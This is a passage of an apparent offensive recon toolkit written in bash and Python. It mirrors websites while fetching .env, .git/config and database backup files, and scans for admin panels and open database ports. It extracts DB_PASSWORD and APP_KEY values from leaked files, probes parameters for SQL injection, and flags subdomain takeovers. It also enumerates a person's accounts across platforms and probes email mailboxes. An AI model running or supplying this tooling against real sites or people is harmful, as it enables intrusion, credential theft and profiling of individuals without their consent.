  while read -r t; do [ -z "$t" ] && continue; grep -qxF "$t" "$done_f" && continue
    i=$((i+1)); echo; echo -e "${M}══ $i/$todo  $t ══${D}"; n_auto_run "$t"; echo "$t" >> "$done_f"
  done < "$TARGETS"
  ok complete; notify "batch done"; pause; }

# ================= GRAB =================
GRAB_EXT="html htm php asp aspx jsp js mjs json xml yml yaml toml ini conf env sql sqlite db bak backup old log txt md csv pdf zip tar gz 7z rar css map svg png jpg jpeg gif webp ico mp3 mp4"
grab_common(){ printf '%s\n' robots.txt sitemap.xml .env .env.local .git/config .htaccess web.config \
  package.json composer.json manifest.json sw.js service-worker.js .well-known/security.txt \
  backup.zip backup.sql db.sql dump.sql db.sqlite data.json config.json config.php wp-config.php.bak; }

grab_site(){ panel "site grabber → zip"
  hint "mirrors a site into a zip · domain only, no https"
  local s; s=$(ask site "example: mysite.com"); [ -z "$s" ] && return
  s=$(printf '%s' "$s" | sed -E 's#^https?://##; s#/.*$##'); owner_match "$s" && owner_screen
  scope_check "$s" || return; dz_init "$s"
  echo -e "\n  ${M}[${W}1${M}]${D} full   ${M}[${W}2${M}]${D} code+docs   ${M}[${W}3${M}]${D} custom"
  hint "1 = everything · 2 = code and documents only · 3 = your own extension list"
  local mode ex; read -r -p "$(printf '%b' "  ${C}▸${D} mode: ")" mode
  case $mode in 1)mode=all;ex="";; 2)mode=code;ex="$GRAB_EXT";; 3)mode=code;ex=$(ask "ext" "example: php js sql");ex=${ex:-$GRAB_EXT};; *) return;; esac
  local maxd; maxd=$(ask "depth [3]" "3 is sane · higher = slower"); maxd=${maxd:-3}
  local maxp; maxp=$(ask "pages [400]" "hard page cap"); maxp=${maxp:-400}
  local base="https://$s"; CURL -s -o /dev/null -m 8 "$base" || base="http://$s"
  local out="$DZ/site" state="$DZ/crawl.state" common="$DZ/common.txt"; mkdir -p "$out"; grab_common > "$common"
  local resume=no; [ -f "$state" ] && { resume=yes; ok resuming; }
  step "crawl $base"
  $PY - "$base" "$out" "$maxp" "$maxd" "$mode" "$ex" "$DZ/manifest.txt" "$common" "$state" "$resume" <<'PY'
import sys, os, re, json, hashlib, time, threading, zipfile, requests
from urllib.parse import urljoin, urlparse
from concurrent.futures import ThreadPoolExecutor
from collections import deque, Counter
requests.packages.urllib3.disable_warnings()
start,outdir,maxp,maxd,mode,exts,man,common,state,resume = sys.argv[1:11]
maxp,maxd = int(maxp),int(maxd); EX=set(exts.lower().split()); host=urlparse(start).netloc
MAX=8*1024*1024; lk=threading.Lock(); seen=set(); q=deque(); sv=Counter(); pg=[0]; ac=[0]; ln=[]; last=[0]
if resume=="yes" and os.path.exists(state):
    try:
        d=json.load(open(state)); seen=set(d.get("seen",[])); q=deque((u,0) for u in d.get("q",[])); sv=Counter(d.get("sv",{})); ln=d.get("ln",[])
    except Exception: pass
def cl(r): return re.sub(r"[^A-Za-z0-9._/-]","_",r)
def save(u,p,e,b):
    rel=cl((p or "/index").strip("/") or "index"); qs=urlparse(u).query
    if qs: rel+="__"+hashlib.md5(qs.encode()).hexdigest()[:8]
    if not os.path.splitext(rel)[1] and e: rel+="."+e
    d=os.path.join(outdir,rel.replace("/","_"))
    if os.path.exists(d): return
    try: open(d,"wb").write(b)
    except Exception: return
    with lk: sv[e or "noext"]+=1; ln.append(f"{u} → {d}")
def ext(t):
    o=[]
    for m in re.finditer(r'(?:href|src|action|poster|data-src)=["\']([^"\'#\s>]+)',t,re.I): o.append(m.group(1))
    for m in re.finditer(r'srcset=["\']([^"\']+)',t,re.I):
        for p in m.group(1).split(","): o.append(p.strip().split(" ")[0])
    for m in re.finditer(r'url\(\s*["\']?([^"\')\s]+)',t): o.append(m.group(1))
    for m in re.finditer(r'<loc>\s*([^<\s]+)',t,re.I): o.append(m.group(1))
    for m in re.finditer(r'sourceMappingURL=([^\s*]+)',t): o.append(m.group(1))
    for m in re.finditer(r'(?:fetch|import|require)\s*\(\s*["\']([^"\']{2,140})["\']',t): o.append(m.group(1))
    return o
def fetch(u,dep):
    try:
        with lk:
            if u in seen: return
            seen.add(u)
        r=requests.get(u,headers={"User-Agent":"Mozilla/5.0 Chrome/120"},timeout=12,verify=False,stream=True)
        ct=r.headers.get("content-type","").lower(); b=r.raw.read(MAX+1); c=r.status_code; r.close()
        if c!=200: return
        p=urlparse(u).path; e=os.path.splitext(p)[1].lstrip(".").lower()
        with lk: pg[0]+=1; print(f"\r  {pg[0]}/{maxp} · {sum(sv.values())} saved",end="",flush=True)
        if (mode=="all" or e in EX or any(k in ct for k in ("html","json","javascript","css","xml","text"))) and len(b)<=MAX: save(u,p,e,b)
        if dep<maxd and (any(k in ct for k in ("html","json","javascript","css","xml")) or not ct):
            for l in ext(b.decode("utf-8","ignore")):
                n=urljoin(u,l); pp=urlparse(n)
                if pp.scheme in ("http","https") and pp.netloc.endswith(host):
                    with lk:
                        if n not in seen: q.append((n,dep+1))
    except Exception: pass
def task(u,d):
    try: fetch(u,d)
    finally:
        with lk: ac[0]-=1
if not q:
    q.append((start,0))
    for c in open(common):
        c=c.strip()
        if c: q.append((urljoin(start+"/",c),maxd))
with ThreadPoolExecutor(max_workers=10) as ex:
    while True:
        with lk:
            if pg[0]>=maxp or (ac[0]==0 and not q): break
        while True:
            with lk:
                if not q or ac[0]>=20 or pg[0]>=maxp: break
                u,d=q.popleft(); ac[0]+=1
            ex.submit(task,u,d)
        if time.time()-last[0]>3:
            with lk:
                try: json.dump({"seen":list(seen)[-30000:],"q":[x[0] for x in q],"sv":dict(sv),"ln":ln[-30000:]},open(state,"w"))
                except Exception: pass
            last[0]=time.time()
print(); open(man,"w").writelines(l+"\n" for l in ln)
print(f"  {pg[0]} pages · {sum(sv.values())} files"); print("  "+", ".join(f"{k}×{v}" for k,v in sv.most_common(12)))
zp=os.path.join(os.path.dirname(outdir),f"site_{host.replace(':','_')}.zip")
with zipfile.ZipFile(zp,"w",zipfile.ZIP_DEFLATED) as z:
    for root,_,fs in os.walk(outdir):
        for f in fs:
            fu=os.path.join(root,f); z.write(fu,os.path.relpath(fu,outdir))
    if os.path.exists(man): z.write(man,"MANIFEST.txt")
print(f"  archive: {zp} ({os.path.getsize(zp)//1024} KB)")
PY
  local zp="$DZ/site_${s//[^a-zA-Z0-9]/_}.zip"
  if [ -s "$zp" ]; then ok "$zp"; dz_log grab
    local a; a=$(ask "encrypt? y/N" "y = password-protect the zip")
    if [ "$a" = y ]; then local pw; read -rsp "  ${C}▸${D} password: " pw; echo
      printf '%s' "$pw" | openssl enc -aes-256-cbc -pbkdf2 -iter 300000 -salt -in "$zp" -out "$zp.enc" -pass stdin
      [ -s "$zp.enc" ] && { rm -f "$zp"; ok "$zp.enc"; }; fi
  else bad "no archive"; fi; pause; }

grab_diff(){ panel "diff two grabs"; hint "pick two archive numbers from the list below"
  ls -1t "$DZR"/*/*.zip 2>/dev/null | head -15 | nl -w2 -s') '
  local a b n; n=$(ask first "number of the older grab"); a=$(ls -1t "$DZR"/*/*.zip 2>/dev/null | sed -n "${n}p")
  n=$(ask second "number of the newer grab"); b=$(ls -1t "$DZR"/*/*.zip 2>/dev/null | sed -n "${n}p")
  [ -f "$a" ] && [ -f "$b" ] || { bad "bad pick"; pause; return; }
  local ta tb; ta=$(tmpfile); tb=$(tmpfile); mkdir -p "$ta" "$tb"
  unzip -qo "$a" -d "$ta" 2>/dev/null; unzip -qo "$b" -d "$tb" 2>/dev/null
  ( cd "$tb" && find . -type f ) | sort > "$ta.l"; ( cd "$ta" && find . -type f ) | sort > "$tb.l"
  step added; comm -13 "$tb.l" "$ta.l" | head -40 | sed 's/^/  \033[1;32m+\033[0m /'
  step removed; comm -23 "$tb.l" "$ta.l" | head -40 | sed 's/^/  \033[1;31m-\033[0m /'
  step changed
  while read -r f; do cmp -s "$ta/$f" "$tb/$f" || echo "  ${Y}~${D} $f"; done < <(comm -12 "$tb.l" "$ta.l") | head -40
  pause; }

# ================= AUDIT =================
cve_lookup(){ panel "cve lookup"
  hint "reads the services.xml a recon run produced · version match only"
  local s; s=$(ask "xml [$DZ/services.xml]" "example: ~/tr4gix-mt/dossiers/mysite_1700000000/services.xml"); s=${s:-$DZ/services.xml}
  [ -f "$s" ] || { bad "no xml"; pause; return; }
  $PY - "$s" > "$DZ/services.txt" <<'PY'
import sys, re
x=open(sys.argv[1],errors="ignore").read()
for m in re.finditer(r'portid="(\d+)".*?name="([^"]+)".*?product="([^"]*)".*?version="([^"]*)"',x,re.S):
    if m.group(4): print(f"{m.group(1)}|{m.group(2)}|{m.group(3)} {m.group(4)}")
PY
  sort -u "$DZ/services.txt" -o "$DZ/services.txt"; [ -s "$DZ/services.txt" ] || { warn none; pause; return; }
  $PY - "$DZ/services.txt" <<'PY'
import sys, re
K=[(r"apache",r"2\.4\.(49|50)","CVE-2021-41773","traversal RCE",9.8),(r"openssh",r"^[1-7]\.","CVE-2018-15473","user enum",5.3),
   (r"vsftpd",r"2\.3\.4","backdoor","smiley",10.0),(r"samba",r"3\.[0-5]","CVE-2017-7494","SambaCry",9.8),
   (r"log4j",r"","CVE-2021-44228","Log4Shell",10.0),(r"jenkins",r"","CVE-2024-23897","file read",9.8)]
for l in open(sys.argv[1]):
    p,sv,v=l.strip().split("|")
    for a,b,c,d,s in K:
        if re.search(a,v,re.I) and (not b or re.search(b,v)): print(f"\033[1;31m  [{s}] {p}/{sv} {v} → {c} ({d})\033[0m")
PY
  pause; }

tls_audit(){ panel "tls / headers"
  hint "checks HSTS, CSP, frame options, cookies, cert and https redirect"
  local h; h=$(ask host "example: mysite.com — no https://"); [ -z "$h" ] && return; dz_init "$h"
  $PY - "$h" <<'PY' | tee "$DZ/audit.txt"
import sys, ssl, socket, requests
requests.packages.urllib3.disable_warnings()
h=sys.argv[1]; n=0
try:
    r=requests.get(f"https://{h}",headers={"User-Agent":"Mozilla/5.0"},timeout=12,verify=False)
    hd={k.lower():v for k,v in r.headers.items()}
    for k,m in [("strict-transport-security","HSTS missing"),("content-security-policy","CSP missing"),
                ("x-frame-options","clickjacking"),("x-content-type-options","MIME sniff"),("referrer-policy","referrer leak")]:
        if k not in hd: print(f"  [\033[1;33mmed\033[0m] {m}"); n+=1
    c=r.headers.get("set-cookie","")
    for f,m in (("secure","no Secure"),("httponly","no HttpOnly"),("samesite","no SameSite")):
        if c and f not in c.lower(): print(f"  [\033[1;33mmed\033[0m] cookie {m}"); n+=1
    if requests.get(f"http://{h}",timeout=10,allow_redirects=False).status_code not in (301,302,308):
        print("  [\033[1;33mmed\033[0m] no https redirect"); n+=1
except Exception as e: print(f"  [!] {str(e)[:60]}")
try:
    ctx=ssl.create_default_context()
    with socket.create_connection((h,443),timeout=8) as s:
        with ctx.wrap_socket(s,server_hostname=h) as ss: print(f"  [info] cert expires {ss.getpeercert().get('notAfter')}")
except ssl.SSLCertVerificationError as e: print(f"  [\033[1;31mhigh\033[0m] invalid cert {e.verify_message}"); n+=1
except Exception: pass
print(f"\n  {n} issue(s)")
PY
  pause; }

wayback(){ panel "wayback harvest"
  hint "pulls archived urls for a domain and keeps the interesting ones"
  local d; d=$(ask domain "example: mysite.com"); [ -z "$d" ] && return; dz_init "$d"
  CURL -s "http://web.archive.org/cdx/search/cdx?url=*.$d&output=text&fl=original&collapse=urlkey&limit=5000" \
    | sed 's#^https\?://##' | sort -u > "$DZ/ep.raw"
  grep -iE 'admin|login|backup|\.sql|\.env|\.git|config|api/|upload|dump|\.bak|\.zip|phpmyadmin|adminer|debug' "$DZ/ep.raw" | sort -u > "$DZ/endpoints.txt"
  ok "$(wc -l < "$DZ/endpoints.txt")"; head -30 "$DZ/endpoints.txt"; pause; }

sqli(){ panel "sqli detect"
  hint "error-based only · reads a url list and tests each parameter"
  local s; s=$(ask "list [$DZ/endpoints.txt]" "example: ~/tr4gix-mt/dossiers/mysite_1700/endpoints.txt"); s=${s:-$DZ/endpoints.txt}
  [ -f "$s" ] || { bad "no list"; pause; return; }
  grep -E '=' "$s" | sed 's#^#https://#; s#https://https#https#' | sort -u > "$DZ/sq.txt"
  $PY - "$DZ/sq.txt" <<'PY'
import sys, requests, urllib.parse
requests.packages.urllib3.disable_warnings()
E=[b"SQL syntax",b"mysql_fetch",b"ORA-0",b"PostgreSQL",b"unclosed quotation",b"SQLSTATE"]
for u in [l.strip() for l in open(sys.argv[1])][:50]:
    p=urllib.parse.urlparse(u); q=urllib.parse.parse_qs(p.query,keep_blank_values=True)
    for k in q:
        def b(v):
            d={x:y[0] for x,y in q.items()}; d[k]=v; return p._replace(query=urllib.parse.urlencode(d)).geturl()
        try:
            if any(e in requests.get(b(q[k][0]+"'"),timeout=12,verify=False).content for e in E):
                print(f"\033[1;31m  [ERROR]\033[0m {k}\n     {u}")
        except Exception: pass
PY
  pause; }

takeover(){ panel "subdomain takeover"
  hint "resolves subdomains from crt.sh and compares CNAMEs to known fingerprints"
  local d; d=$(ask domain "example: mysite.com"); [ -z "$d" ] && return; dz_init "$d"
  CURL -s "https://crt.sh/?q=%25.$d&output=json" | jq -r '.[].name_value' 2>/dev/null | sed 's/\*\.//' | sort -u > "$DZ/subs.txt"
  $PY - "$DZ/subs.txt" <<'PY'
import sys, subprocess, requests
F={"github.io":(b"There isn't a GitHub Pages site here","GitHub"),"herokuapp.com":(b"No such app","Heroku"),
   "s3.amazonaws.com":(b"NoSuchBucket","S3"),"netlify.app":(b"Not Found - Request ID","Netlify"),
   "azurewebsites.net":(b"404 Web Site not found","Azure"),"bitbucket.io":(b"Repository not found","Bitbucket")}
for s in [l.strip() for l in open(sys.argv[1])][:100]:
    c=subprocess.run(["dig","+short","CNAME",s],capture_output=True,text=True).stdout.strip()
    for k,(sig,nm) in F.items():
        if k in c:
            try:
                if sig in requests.get(f"http://{s}",timeout=10,verify=False).content: print(f"\033[1;31m  [VULN]\033[0m {s} → {c} ({nm})")
                else: print(f"\033[1;33m  [dangling]\033[0m {s} → {c}")
            except Exception: print(f"\033[1;33m  [dangling]\033[0m {s} → {c}")
            break
PY
  pause; }

dz_html(){ local d=$1 r=$2 img=""
  if have chromium || have chromium-browser || have google-chrome || have wkhtmltoimage; then
    local host; host=$(sed -n '1s/^# //p' "$d/target.md"); [ -n "$host" ] && shot "https://$host" "$d/shot.png" && img="$d/shot.png"
  fi
  { echo '<!DOCTYPE html><meta charset="utf-8"><title>TR4GIX report</title><style>'
    echo 'body{background:#0d1117;color:#c9d1d9;font-family:monospace;padding:24px}h1{color:#ff2e88}'
    echo 'h2{color:#39d0d8;border-bottom:1px solid #30363d}pre{background:#161b22;padding:12px;border-radius:6px;overflow:auto;font-size:12px}'
    echo 'img{max-width:100%;border:1px solid #30363d}</style><h1>TR4GIX report</h1>'
    sed 's/^# //' "$d/target.md" 2>/dev/null | sed 's/^/<p>/; s/$/<\/p>/'; echo "<p>$(date)</p>"
    [ -n "$img" ] && echo "<h2>screenshot</h2><img src=\"data:image/png;base64,$(base64 -w0 "$img")\">"
  } > "$r"
  local s2
  for s2 in recon.txt services.txt panels.txt audit.txt takeover.txt sqli.txt endpoints.txt hits.txt notes.md; do
    [ -s "$d/$s2" ] && { echo "<details open><summary><h2>$s2</h2></summary><pre>" >> "$r"
      sed 's/\x1b\[[0-9;]*m//g; s/</\&lt;/g' "$d/$s2" >> "$r"; echo "</pre></details>" >> "$r"; }
  done
  [ -s "$r" ]; }

dz_report(){ panel report; hint "pick a dossier number, then 1 for markdown or 2 for html"
  local p; p=$(ls -1t "$DZR" 2>/dev/null | head -12 | nl -w2 -s') '); [ -z "$p" ] && { warn none; pause; return; }
  echo "$p"; local n; n=$(ask pick "number from the list"); DZ="$DZR/$(ls -1t "$DZR" | sed -n "${n}p")"
  [ -d "$DZ" ] || { bad "bad pick"; DZ=""; pause; return; }
  echo -e "  ${M}1${D} markdown   ${M}2${D} html"; local f; read -r -p "$(printf '%b' "  ${C}▸${D} format: ")" f
  if [ "$f" = 2 ]; then
    local r="$DZ/report.html"
    dz_html "$DZ" "$r" || { bad "build failed"; pause; return; }
    ok "$r"; local a; a=$(ask "open? y/N" "y = launch in browser"); [ "$a" = y ] && open_url "$r"
  else
    local r="$DZ/REPORT.md"; { echo "# Report"; sed 's/^# //' "$DZ/target.md"; date; } > "$r"
    local s2
    for s2 in recon.txt services.txt panels.txt audit.txt takeover.txt sqli.txt endpoints.txt hits.txt notes.md; do
      [ -s "$DZ/$s2" ] && { echo; echo "## $s2"; sed 's/\x1b\[[0-9;]*m//g' "$DZ/$s2"; } >> "$r"
    done
    ok "$r"
  fi
  pause; }

dz_pdf(){ panel "dossier → pdf"; hint "renders the dossier to html first, then converts"
  local p; p=$(ls -1t "$DZR" 2>/dev/null | head -12 | nl -w2 -s') '); [ -z "$p" ] && { warn none; pause; return; }
  echo "$p"; local n; n=$(ask pick "number from the list"); DZ="$DZR/$(ls -1t "$DZR" | sed -n "${n}p")"
  [ -d "$DZ" ] || { bad "bad pick"; DZ=""; pause; return; }
  local h="$DZ/report.html" out="$DZ/report.pdf"
  dz_html "$DZ" "$h" || { bad "html build failed"; pause; return; }
  if have wkhtmltopdf; then wkhtmltopdf -q "$h" "$out" >/dev/null 2>&1
  elif have chromium; then chromium --headless --disable-gpu --no-sandbox --print-to-pdf="$out" "$h" >/dev/null 2>&1
  elif have google-chrome; then google-chrome --headless --disable-gpu --no-sandbox --print-to-pdf="$out" "$h" >/dev/null 2>&1
  elif have pandoc; then pandoc "$DZ/REPORT.md" -o "$out" >/dev/null 2>&1
  fi
  if [ -s "$out" ]; then ok "$out"; open_url "$out"; else warn "no pdf engine — html kept at $h"; fi
  pause; }

menu_audit(){ while :; do panel audit; hint "severity: high = red · med = yellow · info = blue"; cat <<EOF
$(item 1 "tls / headers")      $(item 4 "sqli detect")
$(item 2 "cve from recon")     $(item 5 "subdomain takeover")
$(item 3 "wayback harvest")    $(item 6 "report md/html")
$(item 7 "open dossier file")  $(item 8 "export dossier pdf")
$(item n "note in dossier")    $(item d "MORE DETAILS ABOUT FILE")
EOF
back; prompt; read -r c
case $c in 1)tls_audit;;2)cve_lookup;;3)wayback;;4)sqli;;5)takeover;;6)dz_report;;
  7)dz_list;;8)dz_pdf;;n)dz_note;;d)recent_files;;0)break;;esac; done; }

# ================= ADMIN / DB =================
seed_adpaths(){ [ -s "$WL/adpaths.txt" ] && return
  printf '%s\n' admin adminpanel administrator administration manage manager controlpanel cpanel \
    webadmin admincp login login.php signin auth panel dashboard backend backoffice wp-admin \
    wp-login.php joomla/administrator phpmyadmin pma myadmin mysql adminer adminer.php db \
    dbadmin database databases sql sqladmin phppgadmin pgadmin mongo-express redis-commander \
    kibana grafana prometheus elasticsearch phpinfo.php server-status webmin plesk whm \
    directadmin cockpit portainer jenkins nagios zabbix netdata config.php .env .git/config \
    backup db.sql dump.sql swagger api-docs graphql > "$WL/adpaths.txt"
  local i; for i in $(seq 1 200); do printf 'admin%s\nadmin%s/\nadmin%s.php\nadmin_%s\n' $i $i $i $i; done >> "$WL/adpaths.txt"
  sort -u "$WL/adpaths.txt" -o "$WL/adpaths.txt"; }

write_adscan(){ cat > "$PH/adscan.py" <<'PY'
import sys, re, hashlib, time, random, requests, concurrent.futures as cf
requests.packages.urllib3.disable_warnings()
SIG=[("phpMyAdmin",[b"phpMyAdmin"]),("Adminer",[b"adminer"]),("WordPress",[b"wp-login",b"wp-admin"]),
 ("cPanel",[b"cPanel"]),("Plesk",[b"Plesk"]),("Webmin",[b"Webmin"]),("Jenkins",[b"Jenkins"]),
 ("Grafana",[b"Grafana"]),("Kibana",[b"kibana"]),("Portainer",[b"Portainer"]),("Joomla",[b"Joomla"]),
 ("Drupal",[b"Drupal"]),("phpinfo",[b"phpinfo()"]),("ENV LEAK",[b"DB_PASSWORD",b"APP_KEY"]),
 ("listing",[b"Index of /"]),("SQL DUMP",[b"INSERT INTO"]),("git config",[b"repositoryformatversion"]),
 ("DB error",[b"SQLSTATE",b"mysql_fetch"])]
L={"ENV LEAK","SQL DUMP","git config"}
def nm(b): return hashlib.md5(re.sub(rb"\s+",b" ",b.lower())[:5000]).hexdigest()
base=sys.argv[2] if len(sys.argv)>2 else None
delay=int(sys.argv[3]) if len(sys.argv)>3 else 0
SOFT=None
if base:
    try:
        g=requests.get(base.rstrip("/")+"/zzq-9143",headers={"User-Agent":"Mozilla/5.0"},timeout=8,verify=False)
        if g.status_code==200 and len(g.content)>200: SOFT=(len(g.content),nm(g.content))
    except Exception: pass
def probe(u):
    try:
        if delay: time.sleep(random.uniform(delay/1000,delay*2/1000))
        r=requests.get(u,headers={"User-Agent":"Mozilla/5.0 Chrome/120"},timeout=9,verify=False,allow_redirects=False,stream=True)
        c=r.status_code; loc=r.headers.get("Location","")
        if c in (301,302,303,307,308) and loc: r.close(); return ("R",u,loc[:60])
        if c in (401,403): r.close(); return ("L",u,f"HTTP {c}")
        if c!=200: r.close(); return (None,u,"")
        b=r.raw.read(120000); r.close()
        if SOFT and abs(len(b)-SOFT[0])<max(80,SOFT[0]*0.05) and nm(b)==SOFT[1]: return ("S",u,"")
        for n,s in SIG:
            if any(x in b for x in s):
                ex=""
                if n in L:
                    m=re.findall(rb"(?:DB_|APP_|password)\w*\s*[=:]\s*\S+",b)
                    if m: ex=b" ".join(m[:3]).decode("utf-8","ignore")[:100]
                return ("F",u,n+("  →  "+ex if ex else ""))
        return (None,u,"")
    except Exception: return (None,u,"")
urls=list(dict.fromkeys(l.strip() for l in open(sys.argv[1]) if l.strip()))[:500]
h=s=0; w=20 if not delay else max(3,int(20/max(delay,1)*4))
with cf.ThreadPoolExecutor(max_workers=w) as ex:
    for res,u,i in ex.map(probe,urls):
        if res=="F": print(f"\033[1;32m  [FOUND]\033[0m  {i}\n           {u}"); h+=1
        elif res=="L": print(f"\033[1;35m  [locked]\033[0m {i}  {u}")
        elif res=="R": print(f"\033[1;33m  [redir]\033[0m  {u} → {i}")
        elif res=="S": s+=1
print(f"\n  {h} confirmed · {s} soft-404 · {len(urls)} probed")
PY
}

ad_ports(){ $PY - "$1" <<'PY'
import socket, sys, concurrent.futures as cf
P={3306:"MySQL",5432:"PostgreSQL",27017:"MongoDB",6379:"Redis",9200:"Elasticsearch",5984:"CouchDB",1433:"MSSQL",7474:"Neo4j"}
def t(p):
    s=socket.socket(); s.settimeout(3)
    try: s.connect((sys.argv[1],p)); s.close(); return p
    except Exception: return None
f=0
with cf.ThreadPoolExecutor(max_workers=10) as ex:
    for r in ex.map(t,P):
        if r: print(f"\033[1;32m  [OPEN]\033[0m {r}/{P[r]}"); f+=1
print(f"  {f} db port(s)" if f else "  no db ports")
PY
}

ad_find(){ panel "admin / database finder"
  hint "domain only · probes admin paths, db ports and dorks, then verifies hits"
  local s; s=$(ask site "example: mysite.com — no https"); [ -z "$s" ] && return
  s=$(printf '%s' "$s" | sed -E 's#^https?://##; s#/.*$##'); owner_match "$s" && owner_screen
  scope_check "$s" || return; seed_adpaths; write_adscan; dz_init "$s"
  local base="https://$s"; CURL -s -o /dev/null -m 8 "$base" || base="http://$s"
  info "$base · $(wc -l < "$WL/adpaths.txt") paths"
  local u="$DZ/paths.txt"; : > "$u"
  while read -r p; do [ -n "$p" ] && echo "$base/$p" >> "$u"; done < "$WL/adpaths.txt"
  step paths; $PY "$PH/adscan.py" "$u" "$base" "$DELAY" | tee "$DZ/panels.txt"
  step "db ports"; ad_ports "$s" | tee -a "$DZ/panels.txt"
  step dorks; : > "$DZ/dork.txt"
  for d in "site:$s inurl:admin" "site:$s intitle:admin" "site:$s inurl:login" "site:$s ext:sql" "site:$s ext:env"; do
    CURL -s -A "$(ua)" --data-urlencode "q=$d" "https://html.duckduckgo.com/html/" | grep -oP 'uddg=\K[^"&]+' \
      | $PY -c "import sys,urllib.parse;[print(urllib.parse.unquote(l.strip())) for l in sys.stdin]" | grep -i "$s" >> "$DZ/dork.txt"; sleep 2; done
  [ -s "$DZ/dork.txt" ] && $PY "$PH/adscan.py" "$DZ/dork.txt" "$base" "$DELAY" | tee -a "$DZ/panels.txt"
  ok "dossier $DZ"; notify "admin finder done"; pause; }

# ================= OSINT =================
SITE_TPL=("https://github.com/%s" "https://gitlab.com/%s" "https://codeberg.org/%s" "https://www.reddit.com/user/%s"
"https://twitter.com/%s" "https://x.com/%s" "https://www.instagram.com/%s/" "https://www.tiktok.com/@%s"
"https://keybase.io/%s" "https://about.me/%s" "https://linktr.ee/%s" "https://www.patreon.com/%s"
"https://www.youtube.com/@%s" "https://soundcloud.com/%s" "https://steamcommunity.com/id/%s"
"https://www.chess.com/member/%s" "https://leetcode.com/%s" "https://www.kaggle.com/%s"
"https://www.behance.net/%s" "https://dribbble.com/%s" "https://unsplash.com/@%s" "https://letterboxd.com/%s"
"https://www.last.fm/user/%s" "https://t.me/%s" "https://vk.com/%s")

o_enrich(){ local f=$1; [ -s "$f" ] || { warn "nothing to enrich"; return; }
  local o="${f%.txt}_details.txt" u t d img n=0
  { echo "# profile details $(date)"; echo; } > "$o"
  while read -r u; do
    u=$(printf '%s' "$u" | sed 's/\x1b\[[0-9;]*m//g; s/^ *\[+\] *//; s/ *$//')
    case "$u" in http*) ;; *) continue;; esac
    t=$(og "$u" title); d=$(og "$u" description); img=$(og "$u" image)
    [ -z "$t$d$img" ] && continue
    n=$((n+1))
    printf "  ${M}│${D} %-38.38s ${DIM}%s${D}\n" "$(printf '%s' "$u" | sed 's#https\?://##')" "$(printf '%s' "${t:-$d}" | cut -c1-34)"
    { echo "== $u"; echo "title: ${t:--}"; echo "desc : ${d:--}"; echo "img  : ${img:--}"; echo; } >> "$o"
    throttle
  done < "$f"
  echo
  if [ "$n" -gt 0 ]; then ok "$n enriched → $o"; LASTFILE="$o"; else warn "no metadata returned"; rm -f "$o"; fi; }

o_user(){ panel "username enum"
  hint "username only, no @ · 25 platforms · then it can pull profile metadata"
  local u; u=$(ask username "example: tr4gix"); owner_match "$u" && owner_screen
  printf '%s\n' "${SITE_TPL[@]}" | xargs -P 16 -I{} bash -c '
    c=$(curl -s -o /dev/null -w "%{http_code}" -L -m 10 -A "Mozilla/5.0" "${1//%s/$2}")
    [ "$c" = 200 ] && printf "  \033[1;32m[+]\033[0m %s\n" "${1//%s/$2}"' _ {} "$u" | sort | tee "$LOOT/user_$u.txt"
  echo; ok "$(wc -l < "$LOOT/user_$u.txt") hit(s)"
  local a; a=$(ask "extract profile details? y/N" "y = titles, bios and avatars per hit")
  [ "$a" = y ] && { step "metadata"; o_enrich "$LOOT/user_$u.txt"; local b; b=$(ask "table view? y/N" "y = compact table of the hits"); [ "$b" = y ] && o_more "$u" "$LOOT/user_$u.txt"; }
  pause; }

o_more(){ local u=$1 f=$2; step "details $u"
  echo -e "  ${M}┌──────────────────┬────────────────────┬────────────┬────────┐${D}"
  echo -e "  ${M}│${W} platform         │ display name       │ joined     │ stats  ${M}│${D}"
  echo -e "  ${M}├──────────────────┼────────────────────┼────────────┼────────┤${D}"
  local l pl d
  while read -r l; do pl=$(printf '%s' "$l" | sed 's/\x1b\[[0-9;]*m//g; s/^ *\[+\] *//; s#https\?://##; s#/.*##')
    case "$l" in
      *github*) d=$(CURL -s "https://api.github.com/users/$u")
        printf "  ${M}│${D} %-16.16s ${M}│${D} %-18.18s ${M}│${D} %-10.10s ${M}│${D} %-6.6s ${M}│${D}\n" "$pl" "$(echo "$d"|jq -r '.name // "-"')" "$(echo "$d"|jq -r '.created_at // "-"'|cut -c1-10)" "r:$(echo "$d"|jq -r '.public_repos // 0')";;
      *reddit*) d=$(CURL -s -A "$(ua)" "https://www.reddit.com/user/$u/about.json")
        printf "  ${M}│${D} %-16.16s ${M}│${D} %-18.18s ${M}│${D} %-10.10s ${M}│${D} %-6.6s ${M}│${D}\n" "$pl" "$(echo "$d"|jq -r '.data.name // "-"')" "-" "k:$(echo "$d"|jq -r '.data.total_karma // 0')";;
      *) printf "  ${M}│${D} %-16.16s ${M}│${D} %-18.18s ${M}│${D} %-10.10s ${M}│${D} %-6.6s ${M}│${D}\n" "$pl" "-" "-" "-";;
    esac; done < "$f"
  echo -e "  ${M}└──────────────────┴────────────────────┴────────────┴────────┘${D}"; dz_log "details $u"; }

o_github(){ panel "github profile"
  hint "public API only · returns bio, company, blog, socials, orgs and repos"
  local u; u=$(ask username "example: torvalds"); [ -z "$u" ] && return
  local d; d=$(CURL -s "https://api.github.com/users/$u")
  if [ "$(echo "$d" | jq -r '.login // empty')" = "" ]; then bad "not found"; pause; return; fi
  local o="$LOOT/github_$u.txt"
  { echo "$d" | jq -r '"url: \(.html_url)\nname: \(.name // "-")\nbio: \(.bio // "-")\ncompany: \(.company // "-")\nblog: \(.blog // "-")\nlocation: \(.location // "-")\ntwitter: \(.twitter_username // "-")\nrepos: \(.public_repos)\ngists: \(.public_gists)\nfollowers: \(.followers)\nfollowing: \(.following)\ncreated: \(.created_at)\nupdated: \(.updated_at)\navatar: \(.avatar_url)"'; } > "$o"
  sed 's/^/  /' "$o"
  echo; step orgs; CURL -s "https://api.github.com/users/$u/orgs" | jq -r '.[]? | "  \(.login)"' 2>/dev/null
  echo; step "recent repos"; CURL -s "https://api.github.com/users/$u/repos?sort=updated&per_page=5" | jq -r '.[]? | "  \(.name) · \(.language // "-") · ★\(.stargazers_count)"' 2>/dev/null
  ok "loot → $o"; pause; }

o_email(){ panel "email osint"; need dig || { pause; return; }
  hint "full address · mx, mailbox probe, gravatar profile and footprint links"
  local e; e=$(ask email "example: someone@gmail.com"); [ -z "$e" ] && return; owner_match "${e%%@*}" && owner_screen
  local g; g=$(printf '%s' "$e" | md5sum | cut -d' ' -f1)
  step mx; dig +short MX "${e#*@}"
  step google; CURL -s -D - -o /dev/null -A "$(ua)" "https://mail.google.com/mail/gxlu?email=$(printf '%s' "$e" | sed 's/@/%40/')" | grep -qi COMPASS= \
